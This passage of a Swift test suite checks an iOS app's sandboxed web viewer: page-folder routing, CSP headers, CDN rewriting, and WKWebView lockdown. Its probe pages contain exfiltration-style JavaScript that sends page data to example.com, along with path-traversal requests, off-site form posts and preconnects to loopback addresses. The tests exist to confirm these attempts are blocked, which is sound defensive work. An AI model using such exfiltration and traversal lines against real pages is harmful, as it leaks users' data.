            worktreeId: nil,
            sessionId: nil,
            workspaceRuntime: nil
        )
        let localContent = localAccess.fullScreenContent(
            text: "<html><head><link rel='stylesheet' href='./style.css'></head></html>",
            sourcePath: "demo/index.html",
            api: nil,
            audioPlayer: nil,
            localWorkspaceRootURL: root
        )
        guard case .html(_, let localPath, let localCtx?) = localContent else {
            Issue.record("Expected hosted .html content for local workspace")
            return
        }
        #expect(localPath == "demo/index.html")
        #expect(localCtx.entryRelativePath == "index.html")
        let (cssBytes, cssMime) = try await localCtx.pageSource.read(relativePath: "style.css")
        #expect(String(decoding: cssBytes, as: UTF8.self) == "/* ok */")
        #expect(cssMime == "text/css")

        let serverEnv = OppiClientEnvironment(
            baseURL: testUnwrap(URL(string: "https://server.example.com:7749")),
            bearerToken: "test-token"
        )
        let api = APIClient(environment: serverEnv)
        let remoteAccess = FileViewerFileAccess(
            source: .workspaceFile,
            serverId: "sha256:remote",
            workspaceId: "ws-1",
            worktreeId: nil,
            sessionId: nil,
            workspaceRuntime: nil
        )
        let remoteContent = remoteAccess.fullScreenContent(
            text: "<html></html>",
            sourcePath: "reports/index.html",
            api: api,
            audioPlayer: nil,
            localWorkspaceRootURL: nil
        )
        guard case .html(_, let remotePath, let remoteCtx?) = remoteContent else {
            Issue.record("Expected hosted .html content for paired server")
            return
        }
        #expect(remotePath == "reports/index.html")
        #expect(remoteCtx.entryRelativePath == "index.html")
        // A host workspace's read reports the file's real host path; the page's files
        // still come from the workspace, which takes the path as the reader named it.
        let resolved = remoteAccess.fullScreenContent(
            text: "<html></html>",
            sourcePath: "/Users/me/site/reports/index.html",
            pagePath: "reports/index.html",
            api: api,
            audioPlayer: nil
        )
        guard case .html(_, let resolvedPath, let resolvedCtx?) = resolved else {
            Issue.record("Expected hosted .html content for a workspace file with a resolved host path")
            return
        }
        #expect(resolvedPath == "/Users/me/site/reports/index.html")
        #expect(try (resolvedCtx.pageSource as? ServerFolderPageSource)?.resolveServerPath(for: "app.js") == "reports/app.js")

        func pageContext(_ access: FileViewerFileAccess, path: String, localRoot: URL? = nil) -> SandboxWebPageContext? {
            access.makeHTMLPageContext(sourcePath: path, api: api, localWorkspaceRootURL: localRoot)
        }
        func access(_ source: FileBrowserContentSource, revision: String? = nil) -> FileViewerFileAccess {
            var access = FileViewerFileAccess(
                source: source, serverId: "sha256:remote", workspaceId: "ws-1",
                worktreeId: nil, sessionId: "session-1", workspaceRuntime: nil
            )
            access.revision = revision
            return access
        }
        #expect(pageContext(access(.workspaceFile, revision: "HEAD"), path: "reports/index.html") != nil)
        #expect(pageContext(access(.sessionFile(sessionId: "session-1")), path: "out/index.html") != nil)
        // A host file's page reads its own folder, on a paired server and on This iPhone alike.
        let hostPage = try #require(pageContext(access(.hostFile), path: "/Users/me/site/index.html"))
        #expect(hostPage.entryRelativePath == "index.html")
        #expect(try (hostPage.pageSource as? ServerFolderPageSource)?.resolveServerPath(for: "app.js") == "/Users/me/site/app.js")
        let homePage = try #require(pageContext(access(.hostFile), path: "~/.config/fun/stage-demo/index.html", localRoot: root))
        #expect(try (homePage.pageSource as? ServerFolderPageSource)?.resolveServerPath(for: "app.js") == "~/.config/fun/stage-demo/app.js")
        // A host path that names no folder gets none; the page loads alone.
        #expect(pageContext(access(.hostFile), path: "site/index.html") == nil)
        #expect(pageContext(access(.hostFile), path: "/Users/me/../site/index.html") == nil)
        // A touched file's folder routes as the file does: the host for a host path, else the session's copy.
        let touched = access(.sessionTouched(SessionTouchedFileOrigin(
            sessionId: "session-1", workspaceRuntime: .host, hostMount: "/Users/me/site"
        )))
        let touchedOutside = try #require(pageContext(touched, path: "/Users/me/other/index.html"))
        #expect(try (touchedOutside.pageSource as? ServerFolderPageSource)?.resolveServerPath(for: "a.js") == "/Users/me/other/a.js")
        let touchedRelative = try #require(pageContext(touched, path: "out/index.html"))
        #expect(try (touchedRelative.pageSource as? ServerFolderPageSource)?.resolveServerPath(for: "a.js") == "out/a.js")
        let sandboxTouched = access(.sessionTouched(SessionTouchedFileOrigin(
            sessionId: "session-1", workspaceRuntime: .sandbox, hostMount: nil
        )))
        let guestPage = try #require(pageContext(sandboxTouched, path: "/workspace/site/index.html"))
        #expect(try (guestPage.pageSource as? ServerFolderPageSource)?.resolveServerPath(for: "a.js") == "/workspace/site/a.js")
        // An absolute path is never a workspace page folder; a session file
        // (such as a completed `write` tool row) accepts non-broad absolute or
        // guest folders while still refusing broad folders like `/` or `~/Desktop`.
        #expect(pageContext(access(.workspaceFile), path: "/etc/index.html") == nil)
        let sessionAbsPage = try #require(pageContext(access(.sessionFile(sessionId: "session-1")), path: "/tmp/demo/index.html"))
        #expect(try (sessionAbsPage.pageSource as? ServerFolderPageSource)?.resolveServerPath(for: "app.js") == "/tmp/demo/app.js")
        #expect(pageContext(access(.sessionFile(sessionId: "session-1")), path: "/index.html") == nil)
        #expect(pageContext(access(.sessionFile(sessionId: "session-1")), path: "~/Desktop/index.html") == nil)
        // Without a server there is nothing to read the folder from.
        #expect(access(.hostFile).makeHTMLPageContext(sourcePath: "/Users/me/site/index.html", api: nil, localWorkspaceRootURL: nil) == nil)
    }
}

private struct MemoryPageSource: PageSource {
    let files: [String: (Data, String)]

    func read(relativePath: String) async throws -> (data: Data, mimeType: String) {
        let normalized = try SandboxWebPathConfinement.normalizeRelativePath(relativePath)
        guard let entry = files[normalized] else {
            throw PageSourceError.notFound
        }
        return entry
    }
}

// MARK: - Scheme handler (real handler, recorded tasks)

@MainActor
@Suite("Sandbox web host: scheme handler responses and task lifetime")
struct SandboxWebSchemeHandlerTests {
    /// What the handler answered one request, as WebKit would see it.
    private final class RecordingSchemeTask: NSObject, WKURLSchemeTask {
        let request: URLRequest
        var responses: [HTTPURLResponse] = []
        var body = Data()
        var finishCount = 0
        var failure: (any Error)?

        init(_ url: String) {
            request = URLRequest(url: testUnwrap(URL(string: url)))
        }

        func didReceive(_ response: URLResponse) {
            responses.append(testUnwrap(response as? HTTPURLResponse))
        }

        func didReceive(_ data: Data) {
            body.append(data)
        }

        func didFinish() {
            finishCount += 1
        }

        func didFailWithError(_ error: any Error) {
            failure = error
        }
    }

    /// Holds every read until `release()`, answering the Nth read with `call-N`.
    private final class GatedPageSource: PageSource, @unchecked Sendable {
        private let lock = NSLock()
        private var callCount = 0
        private var waiting: [CheckedContinuation<Void, Never>] = []

        var calls: Int { lock.withLock { callCount } }

        func read(relativePath: String) async throws -> (data: Data, mimeType: String) {
            var call = 0
            await withCheckedContinuation { (continuation: CheckedContinuation<Void, Never>) in
                lock.withLock {
                    callCount += 1
                    call = callCount
                    waiting.append(continuation)
                }
            }
            return (Data("call-\(call)".utf8), "text/plain")
        }

        func release() {
            let released = lock.withLock {
                defer { waiting.removeAll() }
                return waiting
            }
            released.forEach { $0.resume() }
        }
    }

    private let host = "view-headers"

    @Test("every response, of any type or status, carries the hosted CSP and no-store")
    func everyResponseCarriesHostedCSP() async throws {
        let fm = FileManager.default
        let libRoot = fm.temporaryDirectory.appendingPathComponent("oppi-lib-headers-\(UUID().uuidString)", isDirectory: true)
        let libDir = libRoot.appendingPathComponent("Libraries/demo/1.0.0", isDirectory: true)
        try fm.createDirectory(at: libDir, withIntermediateDirectories: true)
        defer { try? fm.removeItem(at: libRoot) }
        try Data("export {};".utf8).write(to: libDir.appendingPathComponent("demo.mjs"))
        let manifest = try SandboxWebLibraryManifest.decode(from: Data("""
        {"resources": "r", "libraries": [{"name": "demo", "version": "1.0.0", "runtime": "web",
          "files": [{"path": "Libraries/demo/1.0.0/demo.mjs"}], "importMap": {"demo": "demo.mjs"}}]}
        """.utf8))
        let handler = SandboxWebSchemeHandler(
            viewHost: host,
            pageSource: MemoryPageSource(files: [
                "index.html": (Data("<html><head></head></html>".utf8), "text/html"),
                "x.svg": (Data("<svg xmlns='http://www.w3.org/2000/svg'><script>fetch('https://example.com')</script></svg>".utf8), "image/svg+xml"),
                "x.xml": (Data("<r/>".utf8), "application/xml"),
                "x.xhtml": (Data("<html xmlns='http://www.w3.org/1999/xhtml'/>".utf8), "application/octet-stream"),
                "data.json": (Data("{}".utf8), "application/json"),
                "app.js": (Data("1".utf8), "text/javascript"),
            ]),
            manifest: manifest,
            libraryResourceRootURL: libRoot
        )
        let webView = WKWebView(frame: .zero)
        let cases: [(String, Int, String)] = [
            ("page/index.html", 200, "text/html; charset=utf-8"),
            ("page/x.svg", 200, "image/svg+xml; charset=utf-8"),
            ("page/x.xml", 200, "application/xml; charset=utf-8"),
            ("page/x.xhtml", 200, "application/octet-stream"),
            ("page/data.json", 200, "application/json; charset=utf-8"),
            ("page/app.js", 200, "text/javascript; charset=utf-8"),
            ("page/missing.svg", 404, "text/plain; charset=utf-8"),
            ("page/%2e%2e/secret.svg", 403, "text/plain; charset=utf-8"),
            ("elsewhere/x.svg", 403, "text/plain; charset=utf-8"),
            ("lib/demo/1.0.0/demo.mjs", 200, "text/javascript; charset=utf-8"),
            ("lib/demo/1.0.0/missing.mjs", 404, "text/plain; charset=utf-8"),
        ]
        for (path, status, contentType) in cases {
            let task = RecordingSchemeTask("oppi-view://\(host)/\(path)")
            handler.webView(webView, start: task)
            #expect(await waitForMainActorCondition(timeout: .seconds(5)) { task.finishCount == 1 }, "\(path)")
            let response = try #require(task.responses.first, "\(path)")
            #expect(response.statusCode == status, "\(path)")
            #expect(response.value(forHTTPHeaderField: "Content-Type") == contentType, "\(path)")
            #expect(
                response.value(forHTTPHeaderField: "Content-Security-Policy") == SandboxWebHost.hostedDocumentContentSecurityPolicy,
                "\(path)"
            )
            #expect(response.value(forHTTPHeaderField: "Cache-Control") == "no-store", "\(path)")
        }
    }

    @Test("page JS/CSS stay untouched; oppi-cdn serves bundled matches and records offline notices")
    func cdnRoutesServeBundledFilesAndListTheRest() async throws {
        let appBundle = Bundle(for: HTMLRenderView.self)
        let manifest = SandboxWebLibraryManifest.loadBundled(bundle: appBundle)
        let source = MemoryPageSource(files: [
            "index.html": (Data("<html><head></head></html>".utf8), "text/html"),
            "main.js": (Data(#"import * as THREE from "https://unpkg.com/three@0.187.0/build/three.module.js";"#.utf8), "text/javascript"),
            "logo.svg": (Data(#"<svg href="https://unpkg.com/x"/>"#.utf8), "image/svg+xml"),
        ])
        let handler = SandboxWebSchemeHandler(
            viewHost: host,
            pageSource: source,
            manifest: manifest,
            libraryResourceRootURL: appBundle.resourceURL,
            cdnLoader: OfflineStubCDNLoader()
        )
        let webView = WKWebView(frame: .zero)
        func get(_ fullURL: String) async -> RecordingSchemeTask {
            let task = RecordingSchemeTask(fullURL)
            handler.webView(webView, start: task)
            _ = await waitForMainActorCondition(timeout: .seconds(5)) { task.finishCount == 1 }
            return task
        }

        let html = String(decoding: await get("oppi-view://\(host)/page/index.html").body, as: UTF8.self)
        #expect(html.contains(#""https://unpkg.com/":"oppi-cdn://unpkg.com/""#), "\(html)")
        // No blanket text replace in sibling JS or SVG files.
        #expect(String(decoding: await get("oppi-view://\(host)/page/main.js").body, as: UTF8.self)
            == #"import * as THREE from "https://unpkg.com/three@0.187.0/build/three.module.js";"#)
        #expect(String(decoding: await get("oppi-view://\(host)/page/logo.svg").body, as: UTF8.self).contains("https://unpkg.com/x"))

        let module = await get("oppi-cdn://unpkg.com/three@0.187.0/build/three.module.js")
        #expect(module.responses.first?.statusCode == 200)
        #expect(module.responses.first?.value(forHTTPHeaderField: "Content-Type") == "text/javascript; charset=utf-8")
        #expect(module.responses.first?.value(forHTTPHeaderField: "Access-Control-Allow-Origin") == "*")
        let bundledModule = try Data(contentsOf: try #require(appBundle.resourceURL)
            .appendingPathComponent("Libraries/three/0.187.0/three.module.js"))
        #expect(module.body == bundledModule)

        let missing = await get("oppi-cdn://unpkg.com/lil-gui@0.19.2/dist/lil-gui.esm.js")
        #expect(missing.responses.first?.statusCode == 502)
        _ = await get("oppi-cdn://unpkg.com/lil-gui@0.19.2/dist/lil-gui.esm.js")
        let noticesTask = await get("oppi-view://\(host)/oppi/notices")
        let json = try #require(try JSONSerialization.jsonObject(with: noticesTask.body) as? [String: Any])
        let list = try #require(json["notices"] as? [[String: Any]])
        #expect(list.count == 1)
        #expect((list[0]["text"] as? String) == "Not available offline: https://unpkg.com/lil-gui@0.19.2/dist/lil-gui.esm.js")
        #expect((list[0]["kind"] as? String) == "error")
        #expect((list[0]["blocked"] as? Bool) == false)
    }

    @Test("a stopped request is never answered, and a later request on the same task identity is")
    func stoppedThenRestartedTaskGetsOneAnswer() async throws {
        let source = GatedPageSource()
        let handler = SandboxWebSchemeHandler(viewHost: host, pageSource: source, manifest: .empty)
        let webView = WKWebView(frame: .zero)
        // One object, so the second start reuses the first's ObjectIdentifier exactly.
        let task = RecordingSchemeTask("oppi-view://\(host)/page/data.txt")

        handler.webView(webView, start: task)
        #expect(await waitForMainActorCondition(timeout: .seconds(5)) { source.calls == 1 })
        handler.webView(webView, stop: task)
        handler.webView(webView, start: task)
        #expect(await waitForMainActorCondition(timeout: .seconds(5)) { source.calls == 2 })
        source.release()

        #expect(await waitForMainActorCondition(timeout: .seconds(5)) { task.finishCount == 1 })
        #expect(await waitForMainActorConditionToStayTrue(for: .milliseconds(300)) { task.finishCount == 1 })
        #expect(task.responses.count == 1)
        #expect(String(decoding: task.body, as: UTF8.self) == "call-2")

        // A task stopped before its read finishes gets nothing at all.
        let stopped = RecordingSchemeTask("oppi-view://\(host)/page/other.txt")
        handler.webView(webView, start: stopped)
        #expect(await waitForMainActorCondition(timeout: .seconds(5)) { source.calls == 3 })
        handler.webView(webView, stop: stopped)
        source.release()
        #expect(await waitForMainActorConditionToStayTrue(for: .milliseconds(300)) {
            stopped.responses.isEmpty && stopped.finishCount == 0
        })
    }
}

// MARK: - Simulator integration tests (real WKWebView)

@MainActor
@Suite("Sandbox web host: simulator WKWebView security & folder loading")
struct SandboxWebHostIntegrationTests {
    private final class ProbeDelegate: NSObject, WKNavigationDelegate, WKUIDelegate, WKScriptMessageHandler {
        let allowedHost: String
        var didFinish = false
        /// Navigations the host decision cancelled outright.
        var cancelledNavigations: [String] = []
        /// Navigations the host decision handed to the app's opener (behind its confirm).
        var openedExternally: [String] = []
        /// Every navigation WebKit asked about, with the type it reported.
        var navigationTypes: [String: WKNavigationType] = [:]
        var refusedPopups: [String] = []
        var messages: [String] = []

        init(allowedHost: String) {
            self.allowedHost = allowedHost
        }

        func webView(
            _ webView: WKWebView,
            decidePolicyFor navigationAction: WKNavigationAction,
            decisionHandler: @escaping @MainActor @Sendable (WKNavigationActionPolicy) -> Void
        ) {
            let url = navigationAction.request.url?.absoluteString ?? "nil"
            navigationTypes[url] = navigationAction.navigationType
            switch SandboxWebHost.hostedDocumentNavigationDecision(
                url: navigationAction.request.url,
                navigationType: navigationAction.navigationType,
                allowedViewHost: allowedHost
            ) {
            case .allow:
                decisionHandler(.allow)
            case .cancel:
                cancelledNavigations.append(url)
                decisionHandler(.cancel)
            case .openExternally(let link):
                openedExternally.append(link.absoluteString)
                decisionHandler(.cancel)
            }
        }

        func webView(
            _ webView: WKWebView,
            createWebViewWith configuration: WKWebViewConfiguration,
            for navigationAction: WKNavigationAction,
            windowFeatures: WKWindowFeatures
        ) -> WKWebView? {
            refusedPopups.append(navigationAction.request.url?.absoluteString ?? "nil")
            return nil
        }

        func webView(
            _ webView: WKWebView,
            requestMediaCapturePermissionFor origin: WKSecurityOrigin,
            initiatedByFrame frame: WKFrameInfo,
            type: WKMediaCaptureType,
            decisionHandler: @escaping @MainActor (WKPermissionDecision) -> Void
        ) {
            decisionHandler(.deny)
        }

        func webView(_ webView: WKWebView, didFinish navigation: WKNavigation!) {
            didFinish = true
        }

        func userContentController(_ userContentController: WKUserContentController, didReceive message: WKScriptMessage) {
            messages.append(String(describing: message.body))
        }
    }

    @Test("probe page enforces CSP, sibling fetch, cross-view isolation, and navigation/popup/form lockdown")
    func simulatorSecurityProbeEnforcesAllHostGuarantees() async throws {
        let fm = FileManager.default
        let libRoot = fm.temporaryDirectory.appendingPathComponent("oppi-lib-root-\(UUID().uuidString)", isDirectory: true)
        let libDir = libRoot.appendingPathComponent("Libraries/demo/1.0.0", isDirectory: true)
        try fm.createDirectory(at: libDir, withIntermediateDirectories: true)
        defer { try? fm.removeItem(at: libRoot) }
        try Data("export const libTag = 'bundled-demo-1.0.0';\n".utf8)
            .write(to: libDir.appendingPathComponent("demo.mjs"))

        let manifestJSON = """
        {
          "resources": "Oppi/Resources",
          "libraries": [{
            "name": "demo",
            "version": "1.0.0",
            "runtime": "web",
            "files": [{"path": "Libraries/demo/1.0.0/demo.mjs"}],
            "importMap": {"demo": "demo.mjs"}
          }]
        }
        """
        let manifest = try SandboxWebLibraryManifest.decode(from: Data(manifestJSON.utf8))
        let viewHost = SandboxWebHost.makeViewHost()
        let otherHost = SandboxWebHost.makeViewHost()

        let probeHTML = """
        <!doctype html>
        <html>
        <head>
          <meta charset="utf-8">
          <link rel="stylesheet" href="./style.css">
        </head>
        <body>
          <button id="inline-btn" onclick="window.__onclickRan = true;">Click</button>
          <a id="blank-link" target="_blank" href="https://example.com/blank">Blank</a>
          <a id="blank-same-origin" target="_blank" href="./data.csv">BlankSame</a>
          <a id="exfil-link" href="https://example.com/exfil">Exfil</a>
          <form id="post-form" method="post" action="https://example.com/submit">
            <input name="x" value="1">
          </form>
          <script>
            window.__inlineRan = true;
            document.getElementById("inline-btn").click();
          </script>
          <script src="https://example.com/external.js"></script>
          <script src="other-scheme://host/external.js"></script>
          <script type="module">
            import { libTag } from "demo";
            import { siblingTag } from "./helper.js";

            async function tryFetch(url) {
              try {
                const res = await fetch(url);
                const text = await res.text();
                return `OK:${res.status}:${text.trim()}`;
              } catch (err) {
                return `ERR:${String(err)}`;
              }
            }

            const sameOriginFetch = await tryFetch("./data.csv");
            const missingFetch = await tryFetch("./nope.csv");
            const traversalFetch = await tryFetch("./%2e%2e/secret.txt");
            const crossViewFetch = await tryFetch("oppi-view://\(otherHost)/page/data.csv");
            const httpsFetch = await tryFetch("https://example.com/");
            // In-memory payloads a model loader fetches: never the network.
            const blobFetch = await tryFetch(URL.createObjectURL(new Blob(["x"])));
            const dataFetch = await tryFetch("data:text/plain,x");

            const popupResult = window.open("https://example.com/popup", "_blank");
            // A script-made click carrying page data, with no user gesture.
            const exfil = document.getElementById("exfil-link");
            exfil.href = "https://example.com/exfil?d=" + encodeURIComponent(sameOriginFetch);
            exfil.click();
            document.getElementById("blank-link").click();
            document.getElementById("post-form").submit();
            window.location.href = "https://example.com/redirect";

            await new Promise(r => setTimeout(r, 250));
            window.__securityResult = {
              origin: location.origin,
              href: location.href,
              cssApplied: getComputedStyle(document.body).backgroundColor,
              inlineRan: !!window.__inlineRan,
              onclickRan: !!window.__onclickRan,
              libTag,
              siblingTag,
              sameOriginFetch,
              missingFetch,
              traversalFetch,
              crossViewFetch,
              httpsFetch,
              blobFetch,
              dataFetch,
              popupWasNil: popupResult === null,
              violations: window.__violations || []
            };
            window.__securityDone = true;
          </script>
        </body>
        </html>
        """

        let pageSource = MemoryPageSource(files: [
            "index.html": (Data(probeHTML.utf8), "text/html"),
            "style.css": (Data("body { background-color: rgb(18, 34, 56); }".utf8), "text/css"),
            "helper.js": (Data("export const siblingTag = 'sibling-esm-ok';".utf8), "text/javascript"),
            "data.csv": (Data("k,v\nok,1\n".utf8), "text/csv"),
        ])

        let handler = SandboxWebSchemeHandler(
            viewHost: viewHost,
            pageSource: pageSource,
            manifest: manifest,
            libraryResourceRootURL: libRoot
        )
        let delegate = ProbeDelegate(allowedHost: viewHost)
        let config = SandboxWebHost.makeHostedDocumentConfiguration(schemeHandler: handler)
        #expect(await SandboxWebHost.installNetworkBlocker(in: config.userContentController))
        config.userContentController.add(delegate, name: "probe")
        config.userContentController.addUserScript(WKUserScript(
            source: """
            window.__violations = [];
            document.addEventListener("securitypolicyviolation", e => {
              window.__violations.push(`${e.effectiveDirective}:${e.blockedURI}`);
            });
            """,
            injectionTime: .atDocumentStart,
            forMainFrameOnly: true
        ))

        let window = makeTestWindow(frame: CGRect(x: 0, y: 0, width: 320, height: 480))
        let webView = WKWebView(frame: window.bounds, configuration: config)
        webView.navigationDelegate = delegate
        webView.uiDelegate = delegate
        window.addSubview(webView)
        window.isHidden = false
        defer { window.isHidden = true }

        let entryURL = try #require(SandboxWebHost.pageURL(viewHost: viewHost, relativePath: "index.html"))
        webView.load(URLRequest(url: entryURL))
        #expect(await waitForMainActorCondition(timeout: .seconds(10)) { delegate.didFinish })

        let deadline = ContinuousClock.now + .seconds(10)
        while ContinuousClock.now < deadline {
            if let done = try? await webView.evaluateJavaScript("Boolean(window.__securityDone)") as? Bool, done {
                break
            }
            try? await Task.sleep(for: .milliseconds(50))
        }

        let result = try #require(try await webView.evaluateJavaScript("window.__securityResult") as? [String: Any])
        let violations = (result["violations"] as? [String]) ?? []

        // Origin stayed pinned on our own view host despite location.href / window.open / form post / target=_blank.
        #expect(result["origin"] as? String == "oppi-view://\(viewHost)")
        #expect(result["href"] as? String == entryURL.absoluteString)
        #expect(webView.url?.absoluteString == entryURL.absoluteString)

        // Sibling CSS, ES module, import-map library, inline script, and onclick all ran.
        #expect(result["cssApplied"] as? String == "rgb(18, 34, 56)")
        #expect(result["inlineRan"] as? Bool == true)
        #expect(result["onclickRan"] as? Bool == true)
        #expect(result["libTag"] as? String == "bundled-demo-1.0.0")
        #expect(result["siblingTag"] as? String == "sibling-esm-ok")

        // Same-origin sibling fetch allowed; missing -> 404; traversal -> 403; cross-view & https -> blocked by CSP.
        #expect((result["sameOriginFetch"] as? String)?.hasPrefix("OK:200:") == true)
        #expect((result["missingFetch"] as? String)?.hasPrefix("OK:404:") == true)
        #expect((result["traversalFetch"] as? String)?.hasPrefix("OK:403:") == true)
        #expect((result["crossViewFetch"] as? String)?.hasPrefix("ERR:") == true)
        #expect((result["httpsFetch"] as? String)?.hasPrefix("ERR:") == true)
        #expect(result["blobFetch"] as? String == "OK:200:x")
        #expect(result["dataFetch"] as? String == "OK:200:x")
        #expect(result["popupWasNil"] as? Bool == true)

        // CSP violations recorded for external scripts, cross-view fetch, https fetch, and form-action.
        #expect(violations.contains { $0.contains("https://example.com/external.js") })
        #expect(violations.contains { $0.contains("other-scheme://host/external.js") })
        #expect(violations.contains { $0.contains("oppi-view://\(otherHost)/page/data.csv") })
        #expect(violations.contains { $0.contains("https://example.com/") })
        #expect(violations.contains { $0.hasPrefix("form-action:") })

        // Off-scheme navigation & external target=_blank cancelled; unprompted window.open returned null.
        #expect(delegate.cancelledNavigations.contains { $0.hasPrefix("https://example.com/redirect") })
        #expect(!delegate.openedExternally.contains { $0.hasPrefix("https://example.com/redirect") })

        // WebKit reports a script's `a.click()` with no gesture as a tapped link, so the
        // host decision alone would hand it to the opener: HTMLRenderView's confirm is
        // what stands between it and the browser (see the HTMLRenderView test below).
        let exfilURL = try #require(delegate.openedExternally.first { $0.hasPrefix("https://example.com/exfil?d=") })
        #expect(delegate.navigationTypes[exfilURL] == .linkActivated)
        #expect(!delegate.cancelledNavigations.contains(exfilURL))

        // User-activated external target=_blank is cancelled in decidePolicyFor;
        // user-activated same-origin target=_blank reaches createWebViewWith and returns nil.
        _ = try? await webView.evaluateJavaScript("document.getElementById('blank-link').click()")
        _ = try? await webView.evaluateJavaScript("document.getElementById('blank-same-origin').click()")
        #expect(await waitForMainActorCondition(timeout: .seconds(5)) {
            (delegate.cancelledNavigations + delegate.openedExternally).contains { $0.hasPrefix("https://example.com/blank") }
                && delegate.refusedPopups.contains { $0.contains("/page/data.csv") }
        })
        #expect(webView.url?.absoluteString == entryURL.absoluteString)
    }

    @Test("a sibling SVG the page navigates to runs under the hosted CSP and cannot reach the network")
    func siblingSVGNavigationStaysOffline() async throws {
        let viewHost = SandboxWebHost.makeViewHost()
        let svg = """
        <svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><script><![CDATA[
          window.__violations = [];
          document.addEventListener("securitypolicyviolation", e => window.__violations.push(e.effectiveDirective + ":" + e.blockedURI));
          (async () => {
            let sibling = "", remote = "";
            try { const r = await fetch("./data.csv"); sibling = "OK:" + (await r.text()).trim(); } catch (e) { sibling = "ERR"; }
            try { await fetch("https://example.com/leak?d=" + encodeURIComponent(sibling), {mode: "no-cors"}); remote = "OK"; } catch (e) { remote = "ERR"; }
            await new Promise(r => setTimeout(r, 100));
            window.__svgResult = JSON.stringify({sibling, remote, violations: window.__violations});
          })();
        ]]></script></svg>
        """
        let handler = SandboxWebSchemeHandler(
            viewHost: viewHost,
            pageSource: MemoryPageSource(files: [
                "index.html": (Data("<!doctype html><script>location.href = './x.svg';</script>".utf8), "text/html"),
                "x.svg": (Data(svg.utf8), "image/svg+xml"),
                "data.csv": (Data("secret-row".utf8), "text/csv"),
            ]),
            manifest: .empty
        )
        let delegate = ProbeDelegate(allowedHost: viewHost)
        let window = makeTestWindow(frame: CGRect(x: 0, y: 0, width: 320, height: 480))
        let configuration = SandboxWebHost.makeHostedDocumentConfiguration(schemeHandler: handler)
        #expect(await SandboxWebHost.installNetworkBlocker(in: configuration.userContentController))
        let webView = WKWebView(frame: window.bounds, configuration: configuration)
        webView.navigationDelegate = delegate
        webView.uiDelegate = delegate
        window.addSubview(webView)
        window.isHidden = false
        defer { window.isHidden = true }

        webView.load(URLRequest(url: try #require(SandboxWebHost.pageURL(viewHost: viewHost, relativePath: "index.html"))))
        var raw: String?
        let deadline = ContinuousClock.now + .seconds(10)
        while ContinuousClock.now < deadline, raw == nil {
            raw = try? await webView.evaluateJavaScript("window.__svgResult || null") as? String
            if raw == nil { try? await Task.sleep(for: .milliseconds(50)) }
        }
        #expect(webView.url?.absoluteString == "oppi-view://\(viewHost)/page/x.svg")
        let json = try #require(raw)
        let result = try #require(try JSONSerialization.jsonObject(with: Data(json.utf8)) as? [String: Any])
        let violations = (result["violations"] as? [String]) ?? []
        // The SVG may read its own folder, never send it anywhere.
        #expect(result["sibling"] as? String == "OK:secret-row")
        #expect(result["remote"] as? String == "ERR")
        #expect(violations.contains { $0.hasPrefix("connect-src:https://example.com") }, "\(violations)")
    }

    /// CSP does not govern preconnect; the hosted network blocker and dead-end proxy do.
    /// The target is a host name, as an attacker's would be: the proxy gets it unresolved.
    @Test("hosted page: preconnect, fetch and img open no connection; a link still goes to the opener")
    func preconnectOpensNoConnection() async throws {
        // Control: with the proxy cleared, the same preconnect reaches the listener.
        let control = try LoopbackListener(parameters: .tcp)
        defer { control.cancel() }
        let controlPort = try #require(await control.ready())
        try await loadSideChannelPage("""
        <!doctype html><html><head><link rel="preconnect" href="http://localhost:\(controlPort)"></head>
        <body><script>setTimeout(() => { window.__probe = "done"; }, 3000);</script></body></html>
        """, guarded: false)
        #expect(control.connectionCount > 0)

        let tcp = try LoopbackListener(parameters: .tcp)
        defer { tcp.cancel() }
        let port = try #require(await tcp.ready())
        let origin = "http://localhost:\(port)"
        let (raw, delegate) = try await loadSideChannelPage("""
        <!doctype html><html><head>
        <script>
          window.__violations = [];
          document.addEventListener("securitypolicyviolation", e => window.__violations.push(e.effectiveDirective + ":" + e.blockedURI));
        </script>
        <link rel="preconnect" href="\(origin)">
        <link rel="preconnect" href="https://localhost:\(port)">
        <link rel="dns-prefetch" href="http://oppi-dns-prefetch-probe.invalid">
        </head><body>
        <img src="\(origin)/img.png">
        <a id="link" href="\(origin)/link">Link</a>
        <script>
        (async () => {
          let fetched;
          try { await fetch("\(origin)/fetch", {mode: "no-cors"}); fetched = "OK"; } catch (e) { fetched = "ERR"; }
          document.getElementById("link").click();
          await new Promise(r => setTimeout(r, 3000));
          window.__probe = JSON.stringify({fetched, violations: window.__violations});
        })();
        </script></body></html>
        """)
        let json = try #require(raw)
        let result = try #require(try JSONSerialization.jsonObject(with: Data(json.utf8)) as? [String: Any])
        let violations = (result["violations"] as? [String]) ?? []
        #expect(tcp.connectionCount == 0)
        // CSP still blocks fetch and images before the proxy is ever reached.
        #expect(result["fetched"] as? String == "ERR")
        #expect(violations.contains("connect-src:\(origin)/fetch"), "\(violations)")
        #expect(violations.contains("img-src:\(origin)/img.png"), "\(violations)")
        // A link is unchanged: it goes to the app's opener (behind HTMLRenderView's confirm).
        #expect(delegate.openedExternally == ["\(origin)/link"])
    }

    /// Network framework never proxies a loopback, own-address or link-local IP
    /// literal; the network blocker stops those before a connection starts.
    /// A link-local target has no listener here: the probe page includes it, and
    /// only a packet watch on the host can see its connection attempt.
    @Test("HTMLRenderView: preconnect to a loopback or own-address IP literal opens no connection")
    func preconnectToUnproxiedLiteralsOpensNoConnection() async throws {
        var listeners: [LoopbackListener] = []
        defer { listeners.forEach { $0.cancel() } }
        var links = ["http://169.254.77.77:47777"]
        for address in ["127.0.0.1", "::1"] + (Self.ownIPv4Address().map { [$0] } ?? []) {
            let listener = try LoopbackListener(parameters: .tcp, host: NWEndpoint.Host(address))
            listeners.append(listener)
            let port = try #require(await listener.ready())
            let literal = address.contains(":") ? "[\(address)]" : address
            links += ["http://\(literal):\(port)", "https://\(literal):\(port)"]
        }
        let html = """
        <!doctype html><html><head>
        \(links.map { "<link rel=\"preconnect\" href=\"\($0)\">" }.joined())
        </head><body><script>setTimeout(() => { window.__probe = "done"; }, 3000);</script></body></html>
        """

        // Control: with no proxy and no blocker, the same page reaches every listener.
        try await loadSideChannelPage(html, guarded: false)
        #expect(listeners.allSatisfy { $0.connectionCount > 0 }, "\(listeners.map(\.connectionCount))")
        let before = listeners.map(\.connectionCount)

        let context = try #require(SandboxWebPageContext(
            pageSource: MemoryPageSource(files: ["index.html": (Data(html.utf8), "text/html")]),
            entryRelativePath: "index.html"
        ))
        let renderView = HTMLRenderView(htmlString: html, reviewCommentRouter: nil, sourceContext: nil, pageContext: context)
